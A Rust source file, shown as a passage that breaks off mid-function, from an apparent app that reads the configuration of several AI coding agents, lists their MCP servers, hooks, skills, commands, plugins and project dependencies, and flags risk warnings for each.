//! The walk over the folders where each agent and the app keep what the
//! user added, and over the manifests of a project. Files are only read.

use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};

use serde::Serialize;
use serde_json::Value;

use crate::mcp::{self, Dialect, Server, Transport};
use crate::plugins::{self, Source};
use crate::probe::{expand, ProbeSpec};
use crate::risk::{
    command_warnings, display_command, find_program_in, in_temporary_folder, masked_url,
    program_name, secret_warnings, split_words, url_warnings,
};
use crate::skills;
use crate::{deps, jsonc, short, Item, Level, Library, Package, Unreadable, Warning};

/// Files larger than this are not read: no configuration is that big.
const MAX_FILE: u64 = 32 * 1024 * 1024;
/// Folders of a project that never hold its own manifests.
const SKIPPED: [&str; 12] = [
    "node_modules",
    "vendor",
    "target",
    ".git",
    "dist",
    "build",
    ".venv",
    "venv",
    "__pycache__",
    ".next",
    ".cache",
    "out",
];

/// Where each program keeps its configuration on this machine.
#[derive(Debug, Clone, Default)]
pub struct Places {
    pub home: Option<PathBuf>,
    /// `CLAUDE_CONFIG_DIR`, else `~/.claude`.
    pub claude_dir: Option<PathBuf>,
    /// `.claude.json`: in `CLAUDE_CONFIG_DIR` when it is set, else in the
    /// home folder.
    pub claude_json: Option<PathBuf>,
    /// `CLAUDE_CODE_PLUGIN_CACHE_DIR`, else `plugins` in the folder of
    /// Claude Code.
    pub claude_plugins: Option<PathBuf>,
    /// `CODEX_HOME`, else `~/.codex`.
    pub codex_home: Option<PathBuf>,
    pub gemini_dir: Option<PathBuf>,
    pub opencode_dir: Option<PathBuf>,
    pub copilot_dir: Option<PathBuf>,
    /// The folder of the project whose own files are read.
    pub project: Option<PathBuf>,
    /// Where programs are looked for (a `PATH` value). `None`: the `PATH`
    /// of this process.
    pub search_path: Option<std::ffi::OsString>,
}

impl Places {
    /// The usual places, moved by the variables each program reads.
    pub fn usual(
        home: Option<PathBuf>,
        env: &dyn Fn(&str) -> Option<String>,
        project: Option<PathBuf>,
    ) -> Self {
        let set = |name: &str| {
            env(name)
                .filter(|value| !value.trim().is_empty())
                .map(PathBuf::from)
        };
        let claude_config = set("CLAUDE_CONFIG_DIR");
        let claude_dir = claude_config
            .clone()
            .or_else(|| home.as_ref().map(|home| home.join(".claude")));
        let claude_json = match &claude_config {
            Some(dir) => Some(dir.join(".claude.json")),
            None => home.as_ref().map(|home| home.join(".claude.json")),
        };
        let claude_plugins = set("CLAUDE_CODE_PLUGIN_CACHE_DIR")
            .or_else(|| claude_dir.as_ref().map(|dir| dir.join("plugins")));
        let config_home =
            set("XDG_CONFIG_HOME").or_else(|| home.as_ref().map(|home| home.join(".config")));
        Places {
            claude_dir,
            claude_json,
            claude_plugins,
            codex_home: set("CODEX_HOME").or_else(|| home.as_ref().map(|home| home.join(".codex"))),
            gemini_dir: home.as_ref().map(|home| home.join(".gemini")),
            opencode_dir: config_home.map(|dir| dir.join("opencode")),
            copilot_dir: set("COPILOT_HOME")
                .or_else(|| home.as_ref().map(|home| home.join(".copilot"))),
            home,
            project,
            search_path: None,
        }
    }
}

/// What belongs to the app: its own MCP servers, the entries the user added
/// to its menu, its background and the rules of its autopilot.
#[derive(Debug, Clone, Default)]
pub struct AppParts {
    /// The app's own MCP servers: their name in the agents' files, and the
    /// program each one must start.
    pub own_servers: Vec<(String, PathBuf)>,
    /// The configuration file of the app.
    pub config_file: Option<PathBuf>,
    /// `[[agents]]`: name and command.
    pub menu: Vec<(String, String)>,
    pub background: Option<String>,
    /// The rules file of each project's autopilot: project name and file.
    pub rules: Vec<(String, PathBuf)>,
    /// The agents and tools found on this machine: name and where.
    pub programs: Vec<(String, PathBuf)>,
}

/// What the walk found, as the window sees it.
#[derive(Debug, Clone, Default, Serialize)]
pub struct Report {
    /// The project whose files were read, written short.
    pub project: Option<String>,
    pub mcp: Vec<Item>,
    pub plugins: Vec<Item>,
    pub app: Vec<Item>,
    pub libraries: Vec<Library>,
    pub unreadable: Vec<Unreadable>,
}

/// What the window does not see of an item.
#[derive(Debug, Clone, Default)]
pub struct Private {
    /// The file that declares it.
    pub file: Option<PathBuf>,
    /// How to start it, for an MCP server.
    pub probe: Option<ProbeSpec>,
    /// Its packages at exact versions.
    pub packages: Vec<Package>,
}

/// The report and, by item id, what stays in the app.
#[derive(Debug, Clone, Default)]
pub struct Scan {
    pub report: Report,
    pub private: BTreeMap<String, Private>,
}

#[derive(Clone, Copy)]
enum List {
    Mcp,
    Plugins,
    App,
}

struct Walk<'a> {
    places: &'a Places,
    app: &'a AppParts,
    env: &'a dyn Fn(&str) -> Option<String>,
    scan: Scan,
    next: usize,
}

/// Reads everything the user added, for `places.project` too.
pub fn scan(places: &Places, app: &AppParts, env: &dyn Fn(&str) -> Option<String>) -> Scan {
    let mut walk = Walk {
        places,
        app,
        env,
        scan: Scan::default(),
        next: 0,
    };
    walk.scan.report.project = places.project.as_deref().map(|project| walk.label(project));
    walk.claude();
    walk.codex();
    walk.gemini();
    walk.opencode();
    walk.copilot();
    walk.app_parts();
    walk.libraries();
    walk.scan
}

/// The text of `path`: `None` when there is no such file.
fn read(path: &Path) -> Option<Result<String, String>> {
    let meta = fs::metadata(path).ok()?;
    if !meta.is_file() {
        return None;
    }
    if meta.len() > MAX_FILE {
        return Some(Err("too large".to_owned()));
    }
    Some(
        fs::read(path)
            .map_err(|error| error.to_string())
            .map(|bytes| {
                String::from_utf8_lossy(&bytes)
                    .trim_start_matches('\u{feff}')
                    .to_owned()
            }),
    )
}

/// The folders inside `dir`, by name.
fn subfolders(dir: &Path) -> Vec<PathBuf> {
    let mut found: Vec<PathBuf> = fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .map(|entry| entry.path())
        .filter(|path| path.is_dir())
        .collect();
    found.sort();
    found
}

/// The files ending in `.{ext}` in `dir`, by name, and in its folders down
/// to `depth` more levels. Hidden files and folders are left out.
fn command_files(dir: &Path, ext: &str, depth: usize, found: &mut Vec<PathBuf>) {
    let mut entries: Vec<PathBuf> = fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .map(|entry| entry.path())
        .filter(|path| {
            path.file_name()
                .is_some_and(|name| !name.to_string_lossy().starts_with('.'))
        })
        .collect();
    entries.sort();
    for path in entries {
        if path.is_dir() {
            if depth > 0 {
                command_files(&path, ext, depth - 1, found);
            }
        } else if path
            .extension()
            .is_some_and(|found| found.eq_ignore_ascii_case(ext))
            && path.is_file()
        {
            found.push(path);
        }
    }
}

fn same_folder(a: &str, b: &Path) -> bool {
    let form = |path: &str| {
        path.replace('\\', "/")
            .trim_end_matches('/')
            .to_ascii_lowercase()
    };
    form(a) == form(&b.to_string_lossy())
}

fn scope_name(scope: &str) -> &'static str {
    match scope {
        "project" => "project",
        "local" => "local",
        "managed" => "managed",
        _ => "user",
    }
}

impl Walk<'_> {
    fn label(&self, path: &Path) -> String {
        short(path, self.places.home.as_deref())
    }

    fn push(&mut self, list: List, mut item: Item, private: Private) {
        self.next += 1;
        item.id = format!("i{}", self.next);
        self.scan.private.insert(item.id.clone(), private);
        match list {
            List::Mcp => self.scan.report.mcp.push(item),
            List::Plugins => self.scan.report.plugins.push(item),
            List::App => self.scan.report.app.push(item),
        }
    }

    fn unreadable(&mut self, path: &Path, reason: impl Into<String>) {
        let file = self.label(path);
        self.scan.report.unreadable.push(Unreadable {
            file,
            reason: reason.into(),
        });
    }

    /// The text of `path`, telling the user when it is there but cannot be
    /// read.
    fn text(&mut self, path: &Path) -> Option<String> {
        match read(path)? {
            Ok(text) => Some(text),
            Err(reason) => {
                self.unreadable(path, reason);
                None
            }
        }
    }

    /// The JSON of `path` (comments allowed).
    fn json(&mut self, path: &Path) -> Option<Value> {
        let text = self.text(path)?;
        if text.trim().is_empty() {
            return None;
        }
        let value = jsonc::parse(&text);
        if value.is_none() {
            self.unreadable(path, "not JSON");
        }
        value
    }

    fn project_file(&self, relative: &str) -> Option<PathBuf> {
        self.places
            .project
            .as_ref()
            .map(|project| project.join(relative))
    }

    // ---- MCP servers ----

    #[allow(clippy::too_many_arguments)]
    fn server(
        &mut self,
        server: &Server,
        agent: &'static str,
        scope: &'static str,
        via: Option<String>,
        file: &Path,
        vars: Vec<(String, String)>,
        base: Option<&Path>,
    ) {
        let mut item = Item::new("mcp", &server.name, scope);
        item.agent = Some(agent);
        item.via = via;
        item.enabled = Some(server.enabled);
        item.file = Some(self.label(file));
        item.can_probe = true;
        let mut packages = Vec::new();
        let env = self.env;
        match &server.transport {
            Transport::Stdio {
                command,
                args,
                env: pairs,
            } => {
                item.detail = Some(display_command(command, args));
                let (found, package) = command_warnings(command, args);
                item.warnings.extend(found);
                item.warnings.extend(secret_warnings(pairs));
                packages.extend(package);
                let program = expand(command, &vars, env);
                let unfilled = program.contains("${") || program.contains("{env:");
                if !unfilled
                    && find_program_in(&program, self.places.search_path.as_deref()).is_none()
                {
                    item.warnings.push(Warning::about(
                        Level::Warning,
                        "program_missing",
                        program_name(&program),
                    ));
                }
                let mut own = self.app.own_servers.iter();
                if let Some((_, exe)) = own.find(|(name, _)| *name == server.name) {
                    item.via = Some("Terminal_Duck".to_owned());
                    if !same_folder(&program, exe) {
                        item.warnings
                            .push(Warning::new(Level::Warning, "points_elsewhere"));
                    }
                }
            }
            Transport::Http { url, headers, .. } => {
                item.detail = Some(masked_url(url));
                item.warnings.extend(url_warnings(url));
                item.warnings.extend(secret_warnings(headers));
            }
        }
        if !server.enabled {
            item.warnings.push(Warning::new(Level::Info, "disabled"));
        }
        if scope == "project" {
            item.warnings
                .push(Warning::new(Level::Warning, "project_declared"));
        }
        let cwd = server
            .cwd
            .as_deref()
            .map(|cwd| PathBuf::from(expand(cwd, &vars, env)))
            .map(|cwd| match base {
                Some(base) if cwd.is_relative() => base.join(cwd),
                _ => cwd,
            })
            .or_else(|| base.map(Path::to_path_buf))
            .or_else(|| self.places.project.clone())
            .or_else(|| self.places.home.clone());
        let private = Private {
            file: Some(file.to_path_buf()),
            probe: Some(ProbeSpec {
                transport: server.transport.clone(),
                cwd,
                vars,
            }),
            packages,
        };
        self.push(List::Mcp, item, private);
    }

    // ---- hooks and skills ----

    fn hooks_of(
        &mut self,
        root: &Value,
        scope: &'static str,
        via: Option<String>,
        file: &Path,
        vars: &[(String, String)],
    ) -> usize {
        let found = skills::hooks(root);
        for hook in &found {
            let name = match &hook.matcher {
                Some(matcher) => format!("{} · {matcher}", hook.event),
                None => hook.event.clone(),
            };
            let mut item = Item::new("hook", name, scope);
            item.agent = Some("claude");
            item.via = via.clone();
            item.file = Some(self.label(file));
            let words = split_words(&expand(&hook.command, vars, self.env));
            let (program, args) = words
                .split_first()
                .map_or(("", &[][..]), |(p, a)| (p.as_str(), a));
            item.detail = Some(display_command(program, args));
            item.warnings.push(Warning::about(
                Level::Warning,
                "runs_by_itself",
                hook.event.clone(),
            ));
            let (more, _) = command_warnings(program, args);
            item.warnings.extend(more);
            self.push(
                List::Plugins,
                item,
                Private {
                    file: Some(file.to_path_buf()),
                    ..Private::default()
                },
            );
        }
        found.len()
    }

    fn skills_in(
        &mut self,
        dir: &Path,
        agent: &'static str,
        scope: &'static str,
        via: Option<String>,
    ) {
        for folder in subfolders(dir) {
            let name = folder
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default();
            if name.starts_with('.') {
                continue;
            }
            let file = folder.join("SKILL.md");
            let Some(text) = self.text(&file) else {
                continue;
            };
            let head = skills::skill_head(&text);
            let mut item = Item::new(
                "skill",
                head.as_ref()
                    .and_then(|head| head.name.clone())
                    .unwrap_or(name),
                scope,
            );
            item.agent = Some(agent);
            item.via = via.clone();
            item.file = Some(self.label(&file));
            item.invoke = skills::skill_invocation(
                agent,
                &item.name,
                via.as_deref(),
                head.as_ref().and_then(|head| head.user_invocable),
            );
            match &head {
                Some(head) => {
                    item.detail = head
                        .description
                        .as_ref()
                        .map(|text| skills::clip(text, 240));
                    if skills::allows_commands(&head.allowed_tools) {
                        item.warnings
                            .push(Warning::new(Level::Warning, "skill_allows_commands"));
                    }
                }
                None => item
                    .warnings
                    .push(Warning::new(Level::Warning, "bad_manifest")),
            }
            let scripts = count_scripts(&folder, 0);
            if scripts > 0 {
                item.warnings.push(Warning::about(
                    Level::Info,
                    "skill_scripts",
                    scripts.to_string(),
                ));
            }
            self.push(
                List::Plugins,
                item,
                Private {
                    file: Some(file),
                    ..Private::default()
                },
            );
        }
    }

    /// The commands the user calls with a `/`, one file each, in `dir` and
    /// in its folders: Markdown for Claude Code and OpenCode, TOML for
    /// Gemini CLI.
    fn commands_in(
        &mut self,
        dir: &Path,
        agent: &'static str,
        scope: &'static str,
        via: Option<String>,
    ) {
        let ext = if agent == "gemini" { "toml" } else { "md" };
        let depth = if agent == "opencode" { 0 } else { 3 };
        let mut files = Vec::new();
        command_files(dir, ext, depth, &mut files);
        for file in files {
            let Ok(relative) = file.strip_prefix(dir) else {
                continue;
            };
            let relative = relative.to_string_lossy().replace('\\', "/");
            let Some(text) = self.text(&file) else {
                continue;
            };
            let head = if ext == "md" {
                skills::skill_head(&text)
            } else {
                None
            };
            let name = relative
                .rsplit_once('.')
                .map_or(relative.as_str(), |(stem, _)| stem)
                .to_owned();
            let mut item = Item::new("command", name, scope);
            item.agent = Some(agent);
            item.via = via.clone();
            item.file = Some(self.label(&file));
            item.invoke = skills::command_invocation(agent, &relative, via.as_deref());
            item.detail = if ext == "md" {
                skills::markdown_description(&text)
            } else {
                skills::toml_description(&text)
            };
            if head
                .as_ref()
                .is_some_and(|head| skills::allows_commands(&head.allowed_tools))
            {
                item.warnings
                    .push(Warning::new(Level::Warning, "skill_allows_commands"));
            }
            self.push(
                List::Plugins,
                item,
                Private {
                    file: Some(file),
                    ..Private::default()
                },
            );
        }
    }

    // ---- each agent ----

    fn claude(&mut self) {
        let places = self.places;
        let project = places.project.clone();
        let mut approved = None;
        let mut refused = None;
        if let Some(path) = places.claude_json.clone() {
            if let Some(root) = self.json(&path) {
                let found = mcp::claude_json(&root, project.as_deref());
                approved = found.approved;
                refused = found.refused;
                for server in &found.user {
                    self.server(server, "claude", "user", None, &path, Vec::new(), None);
                }
                for server in &found.local {
                    self.server(
                        server,
                        "claude",
                        "local",
                        None,
                        &path,
                        Vec::new(),
                        project.as_deref(),
                    );
                }
            }
        }
        let mut enabled = BTreeMap::new();
        if let Some(path) = self.project_file(".claude/settings.local.json") {
            if let Some(root) = self.json(&path) {
                approved = approved.or_else(|| list(&root, "enabledMcpjsonServers"));
                refused = refused.or_else(|| list(&root, "disabledMcpjsonServers"));
            }
        }
        if let Some(path) = self.project_file(".mcp.json") {
            if let Some(root) = self.json(&path) {
                for mut server in mcp::servers_in(root.get("mcpServers"), Dialect::Plain) {
                    let name = server.name.clone();
                    let refused_here = refused.as_ref().is_some_and(|list| list.contains(&name));
                    let approved_here = approved.as_ref().is_some_and(|list| list.contains(&name));
                    server.enabled = server.enabled && !refused_here;
                    self.server(
                        &server,
                        "claude",
                        "project",
                        None,
                        &path,
                        Vec::new(),
                        project.as_deref(),
                    );
                    if !approved_here && !refused_here {
                        if let Some(item) = self.scan.report.mcp.last_mut() {
                            item.enabled = None;
                            item.warnings
                                .push(Warning::new(Level::Info, "pending_approval"));
                        }
                    }
                }
            }
        }

        // Settings: hooks, and which plugins are on.
        let settings = [
            (
                places
                    .claude_dir
                    .as_ref()
                    .map(|dir| dir.join("settings.json")),
                "user",
            ),
            (self.project_file(".claude/settings.json"), "project"),
            (self.project_file(".claude/settings.local.json"), "local"),
        ];
        for (path, scope) in settings {
            let Some(path) = path else { continue };
            let Some(root) = self.json(&path) else {
                continue;
            };
            enabled.extend(plugins::enabled_plugins(&root));
            self.hooks_of(&root, scope, None, &path, &[]);
        }

        if let Some(dir) = places.claude_plugins.clone() {
            self.claude_plugins(&dir, &enabled);
        }
        if let Some(dir) = places.claude_dir.as_ref().map(|dir| dir.join("skills")) {
            self.skills_in(&dir, "claude", "user", None);
        }
        if let Some(dir) = self.project_file(".claude/skills") {
            self.skills_in(&dir, "claude", "project", None);
        }
        if let Some(dir) = places.claude_dir.as_ref().map(|dir| dir.join("commands")) {
            self.commands_in(&dir, "claude", "user", None);
        }
        if let Some(dir) = self.project_file(".claude/commands") {
            self.commands_in(&dir, "claude", "project", None);
        }
    }

    fn claude_plugins(&mut self, dir: &Path, enabled: &BTreeMap<String, bool>) {
        let markets_file = dir.join("known_marketplaces.json");
        let markets = self
            .json(&markets_file)
            .map(|root| plugins::marketplaces(&root))
            .unwrap_or_default();
        for (name, source) in &markets {
            let mut item = Item::new("marketplace", name, "user");
            item.agent = Some("claude");
            item.source = source.describe();
            item.file = Some(self.label(&markets_file));
            item.warnings = source.warnings();
            let packages = source.package().into_iter().collect();
            self.push(
                List::Plugins,
                item,
                Private {
                    file: Some(markets_file.clone()),
                    probe: None,
                    packages,
                },
            );
        }

        let installed_file = dir.join("installed_plugins.json");
        let Some(root) = self.json(&installed_file) else {
            return;
        };
        for install in plugins::installed(&root) {
            // Installs for another project are not this one's.
            if matches!(install.scope.as_str(), "project" | "local") {
                let here = match (&install.project_path, &self.places.project) {
                    (Some(path), Some(project)) => same_folder(path, project),
                    _ => false,
                };
                if !here {
                    continue;
                }
            }
            let path = install.install_path.as_ref().map(PathBuf::from);
            let manifest = path
                .as_ref()
                .and_then(|path| self.json(&path.join(".claude-plugin").join("plugin.json")));
            let about = manifest.as_ref().map(plugins::manifest).unwrap_or_default();
            let mut item = Item::new("plugin", install.name(), scope_name(&install.scope));
            item.agent = Some("claude");
            item.via = install.marketplace().map(str::to_owned);
            item.version = install.version.clone().or(about.version.clone());
            item.detail = about.description.map(|text| skills::clip(&text, 240));
            item.source = install
                .marketplace()
                .and_then(|market| markets.get(market))
                .and_then(Source::describe);
            item.enabled = enabled.get(&install.id).copied();
            item.file = Some(self.label(&installed_file));
            if item.enabled == Some(false) {
                item.warnings.push(Warning::new(Level::Info, "disabled"));
            }
            match &path {
                Some(path) if path.is_dir() => {}
                _ => item
                    .warnings
                    .push(Warning::new(Level::Warning, "file_missing")),
            }
            let plugin_name = install.name().to_owned();
            self.push(
                List::Plugins,
                item,
                Private {
                    file: Some(installed_file.clone()),
                    ..Private::default()
                },
            );
            let Some(path) = path.filter(|path| path.is_dir()) else {
                continue;
            };
            let vars = vec![(
                "CLAUDE_PLUGIN_ROOT".to_owned(),
                path.to_string_lossy().into_owned(),
            )];
            let mut hooks = 0;
            // Its MCP servers: `.mcp.json`, or `mcpServers` in its manifest.
            let mcp_file = path.join(".mcp.json");
            if let Some(root) = self.json(&mcp_file) {
                let map = root.get("mcpServers").unwrap_or(&root);
                for server in mcp::servers_in(Some(map), Dialect::Plain) {
                    self.server(
                        &server,
                        "claude",
                        "plugin",
                        Some(plugin_name.clone()),
                        &mcp_file,
                        vars.clone(),
                        Some(&path),
                    );
                }
            }
            if let Some(map) = manifest.as_ref().and_then(|root| root.get("mcpServers")) {
                let manifest_file = path.join(".claude-plugin").join("plugin.json");
                for server in mcp::servers_in(Some(map), Dialect::Plain) {
                    self.server(
                        &server,
                        "claude",
                        "plugin",
                        Some(plugin_name.clone()),
                        &manifest_file,
                        vars.clone(),
                        Some(&path),
                    );
                }
            }
            let hooks_file = path.join("hooks").join("hooks.json");
            if let Some(root) = self.json(&hooks_file) {
                hooks += self.hooks_of(
                    &root,
                    "plugin",
                    Some(plugin_name.clone()),
                    &hooks_file,
                    &vars,
                );
            }
            self.skills_in(
                &path.join("skills"),
                "claude",
                "plugin",
                Some(plugin_name.clone()),
            );
            self.commands_in(
                &path.join("commands"),
                "claude",
                "plugin",
                Some(plugin_name.clone()),
            );
            if hooks > 0 {
                if let Some(plugin) = self
                    .scan
                    .report
                    .plugins
                    .iter_mut()
                    .rev()
                    .find(|item| item.kind == "plugin" && item.name == plugin_name)
                {
                    plugin.warnings.push(Warning::about(
                        Level::Warning,
                        "has_hooks",
                        hooks.to_string(),
                    ));
                }
            }
        }
    }

    fn codex(&mut self) {
        let files = [
            (
                self.places
                    .codex_home
                    .as_ref()
                    .map(|dir| dir.join("config.toml")),
                "user",
            ),
            (self.project_file(".codex/config.toml"), "project"),
        ];
        for (path, scope) in files {
            let Some(path) = path else { continue };
            let Some(text) = self.text(&path) else {
                continue;
            };
            match mcp::codex_toml(&text) {
                Ok(servers) => {
                    for server in &servers {
                        let base = self.places.project.clone();
                        self.server(
                            server,
                            "codex",
                            scope,
                            None,
                            &path,
                            Vec::new(),
                            base.as_deref(),
                        );
                    }
                }
                Err(reason) => self.unreadable(&path, reason),
            }
        }
        if let Some(dir) = self
            .places
            .codex_home
            .as_ref()
            .map(|dir| dir.join("skills"))
        {
            self.skills_in(&dir, "codex", "user", None);
        }
    }

    fn gemini(&mut self) {
        let files = [
            (
                self.places
                    .gemini_dir
                    .as_ref()
                    .map(|dir| dir.join("settings.json")),
                "user",
            ),
            (self.project_file(".gemini/settings.json"), "project"),
        ];
        for (path, scope) in files {
            let Some(path) = path else { continue };
            let Some(root) = self.json(&path) else {
                continue;
            };
            for server in mcp::servers_in(root.get("mcpServers"), Dialect::Gemini) {
                let base = self.places.project.clone();
                self.server(
                    &server,
                    "gemini",
                    scope,
                    None,
                    &path,
                    Vec::new(),
                    base.as_deref(),
                );
            }
        }
        if let Some(dir) = self
            .places
            .gemini_dir
            .as_ref()
            .map(|dir| dir.join("commands"))
        {
            self.commands_in(&dir, "gemini", "user", None);
        }
        if let Some(dir) = self.project_file(".gemini/commands") {
            self.commands_in(&dir, "gemini", "project", None);
        }
        let Some(dir) = self
            .places
            .gemini_dir
            .as_ref()
            .map(|dir| dir.join("extensions"))
        else {
            return;
        };
        for folder in subfolders(&dir) {
            let file = folder.join("gemini-extension.json");
            let Some(root) = self.json(&file) else {
                continue;
            };
            let about = plugins::manifest(&root);
            let name = about
                .name
                .clone()
                .or_else(|| folder.file_name().map(|n| n.to_string_lossy().into_owned()))
                .unwrap_or_default();
            let source = self
                .json(&folder.join(".gemini-extension-install.json"))
                .map(|install| gemini_source(&install))
                .unwrap_or(Source::Unknown);
            let mut item = Item::new("extension", &name, "user");
            item.agent = Some("gemini");
            item.version = about.version;
            item.detail = about.description.map(|text| skills::clip(&text, 240));
            item.source = source.describe();
            item.file = Some(self.label(&file));
            item.warnings = source.warnings();
            self.push(
                List::Plugins,
                item,
                Private {
                    file: Some(file.clone()),
                    ..Private::default()
                },
            );
            let mut vars = vec![(
                "extensionPath".to_owned(),
                folder.to_string_lossy().into_owned(),
            )];
            if let Some(project) = &self.places.project {
                vars.push((
                    "workspacePath".to_owned(),
                    project.to_string_lossy().into_owned(),
                ));
            }
            for server in mcp::servers_in(root.get("mcpServers"), Dialect::Gemini) {
                self.server(
                    &server,
                    "gemini",
                    "extension",
                    Some(name.clone()),
                    &file,
                    vars.clone(),
                    Some(&folder),
                );
            }
            self.skills_in(
                &folder.join("skills"),
                "gemini",
                "extension",
                Some(name.clone()),
            );
            self.commands_in(
                &folder.join("commands"),
                "gemini",
                "extension",
                Some(name.clone()),
            );
        }
    }

    fn opencode(&mut self) {
        let mut files = Vec::new();
        if let Some(dir) = &self.places.opencode_dir {
            files.push((dir.join("opencode.json"), "user"));
            files.push((dir.join("opencode.jsonc"), "user"));
        }
        if let Some(project) = &self.places.project {
            files.push((project.join("opencode.json"), "project"));
            files.push((project.join("opencode.jsonc"), "project"));
        }
        for (path, scope) in files {
            let Some(root) = self.json(&path) else {
                continue;
            };
            for server in mcp::opencode(&root) {
                let base = self.places.project.clone();
                self.server(
                    &server,
                    "opencode",
                    scope,
                    None,
                    &path,
                    Vec::new(),
                    base.as_deref(),
                );
            }
            for plugin in plugins::opencode_plugins(&root) {
                let mut item = Item::new("plugin", &plugin.spec, scope);
                item.agent = Some("opencode");
                item.source = plugin.source.describe();
                item.file = Some(self.label(&path));
                item.warnings = match &plugin.source {
                    // An npm package not from the official marketplace of a
                    // big vendor: third party, said once.
                    Source::Npm(_) => {
                        let mut found = plugin.source.warnings();
                        if found.is_empty() {
                            found.push(Warning::new(Level::Info, "third_party_source"));
                        }
                        found
                    }
                    other => other.warnings(),
                };
                let packages = plugin.source.package().into_iter().collect();
                self.push(
                    List::Plugins,
                    item,
                    Private {
                        file: Some(path.clone()),
                        probe: None,
                        packages,
                    },
                );
            }
        }
        // Plugins dropped in a folder.
        let mut dirs = Vec::new();
        if let Some(dir) = &self.places.opencode_dir {
            dirs.push((dir.join("plugin"), "user"));
            dirs.push((dir.join("plugins"), "user"));
        }
        if let Some(project) = &self.places.project {
            dirs.push((project.join(".opencode").join("plugin"), "project"));
            dirs.push((project.join(".opencode").join("plugins"), "project"));
        }
        for (dir, scope) in dirs {
            let Ok(entries) = fs::read_dir(&dir) else {
                continue;
            };
            let mut files: Vec<PathBuf> = entries.flatten().map(|entry| entry.path()).collect();
            files.sort();
            for file in files {
                let name = file
                    .file_name()
                    .map(|n| n.to_string_lossy().into_owned())
                    .unwrap_or_default();
                if !(file.is_dir() || skills::is_script(&name)) {
                    continue;
                }
                let mut item = Item::new("plugin", &name, scope);
                item.agent = Some("opencode");
                item.source = Some(self.label(&file));
                item.file = Some(self.label(&file));
                item.warnings
                    .push(Warning::new(Level::Info, "local_source"));
                if scope == "project" {
                    item.warnings
                        .push(Warning::new(Level::Warning, "project_declared"));
                }
                self.push(
                    List::Plugins,
                    item,
                    Private {
                        file: Some(file),
                        ..Private::default()
                    },
                );
            }
        }
        // Commands: `commands`, or `command` as older versions named it.
        let mut dirs = Vec::new();
        if let Some(dir) = &self.places.opencode_dir {
            dirs.push((dir.join("commands"), "user"));
            dirs.push((dir.join("command"), "user"));
        }
        if let Some(project) = &self.places.project {
            dirs.push((project.join(".opencode").join("commands"), "project"));
            dirs.push((project.join(".opencode").join("command"), "project"));
        }
        for (dir, scope) in dirs {
            self.commands_in(&dir, "opencode", scope, None);
        }
    }

    fn copilot(&mut self) {
        let Some(path) = self
            .places
            .copilot_dir
            .as_ref()
            .map(|dir| dir.join("mcp-config.json"))
        else {
            return;
        };
        let Some(root) = self.json(&path) else { return };
        for server in mcp::servers_in(root.get("mcpServers"), Dialect::Plain) {
            let base = self.places.project.clone();
            self.server(
                &server,
                "copilot",
                "user",
                None,
                &path,
                Vec::new(),
                base.as_deref(),
            );
        }
    }

    // ---- the app ----

    fn app_parts(&mut self) {
        let app = self.app;
        let config = app.config_file.clone();
        for (name, command) in &app.menu {
            let words = split_words(command);
            let mut item = Item::new("agent", name, "app");
            item.file = config.as_deref().map(|path| self.label(path));
            if let Some((program, args)) = words.split_first() {
                item.detail = Some(display_command(program, args));
                let (found, _) = command_warnings(program, args);
                item.warnings.extend(found);
                if find_program_in(program, self.places.search_path.as_deref()).is_none() {
                    item.warnings.push(Warning::about(
                        Level::Warning,
                        "program_missing",
                        program_name(program),
                    ));
                }
            }
            self.push(
                List::App,
                item,
                Private {
                    file: config.clone(),
                    ..Private::default()
                },
            );
        }
        for (name, path) in &app.programs {
            let mut item = Item::new("program", name, "app");
            item.detail = Some(self.label(path));
            if in_temporary_folder(&path.to_string_lossy()) {
                item.warnings
                    .push(Warning::new(Level::Danger, "runs_from_temp"));
            }
            self.push(
                List::App,
                item,
                Private {
                    file: Some(path.clone()),
                    ..Private::default()
                },
            );
        }
        if let Some(image) = app
            .background
            .as_deref()
            .filter(|image| !image.trim().is_empty())
        {
            let path = PathBuf::from(image);
            let name = path
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default();
            let mut item = Item::new("background", name, "app");
            item.detail = Some(self.label(&path));
            item.file = config.as_deref().map(|path| self.label(path));
            if !path.is_file() {
                item.warnings
                    .push(Warning::new(Level::Warning, "file_missing"));
            }
            self.push(
                List::App,
                item,
                Private {
                    file: path.is_file().then_some(path),
                    ..Private::default()
                },
            );
        }
        for (project, file) in &app.rules {
            let mut item = Item::new("rules", project, "app");
            item.detail = Some(self.label(file));
            if !file.is_file() {
                item.warnings
                    .push(Warning::new(Level::Warning, "file_missing"));
            }
            self.push(
                List::App,
                item,
                Private {
                    file: file.is_file().then(|| file.clone()),
                    ..Private::default()
                },
            );
        }
    }

    // ---- libraries of the project ----

    fn libraries(&mut self) {
        let Some(project) = self.places.project.clone() else {
            return;
        };
        let mut folders = vec![project.clone()];
        folders.extend(subfolders(&project).into_iter().filter(|dir| {
            let name = dir
                .file_name()
                .map(|n| n.to_string_lossy().to_ascii_lowercase())
                .unwrap_or_default();
            !name.starts_with('.') && !SKIPPED.contains(&name.as_str())
        }));
        for folder in folders {
            let relative = |name: &str| {
                let path = folder.join(name);
                path.strip_prefix(&project)
                    .map(|path| path.to_string_lossy().replace('\\', "/"))
                    .unwrap_or_else(|_| name.to_owned())
            };
            let near = |name: &str| {
                let here = folder.join(name);
                if here.is_file() {
                    Some(here)
                } else {
                    Some(project.join(name)).filter(|path| path.is_file())
                }
            };
            let read_near =
                |this: &mut Self, name: &str| near(name).and_then(|path| this.text(&path));

            if let Some(manifest) = self.text(&folder.join("package.json")) {
                let lock = read_near(self, "package-lock.json")
                    .or_else(|| read_near(self, "npm-shrinkwrap.json"));
                let other = ["pnpm-lock.yaml", "yarn.lock", "bun.lock", "bun.lockb"]
                    .into_iter()
                    .find(|name| near(name).is_some());
                match deps::npm(&manifest, lock.as_deref(), other, &relative("package.json")) {
                    Ok(library) if !library.direct.is_empty() => {
                        self.library(library, folder.join("package.json"))
                    }
                    Ok(_) => {}
                    Err(reason) => self.unreadable(&folder.join("package.json"), reason),
                }
            }
            if let Some(manifest) = self.text(&folder.join("Cargo.toml")) {
                let lock = read_near(self, "Cargo.lock");
                match deps::cargo(&manifest, lock.as_deref(), &relative("Cargo.toml")) {
                    Ok(library) if !library.direct.is_empty() => {
                        self.library(library, folder.join("Cargo.toml"))
                    }
                    Ok(_) => {}
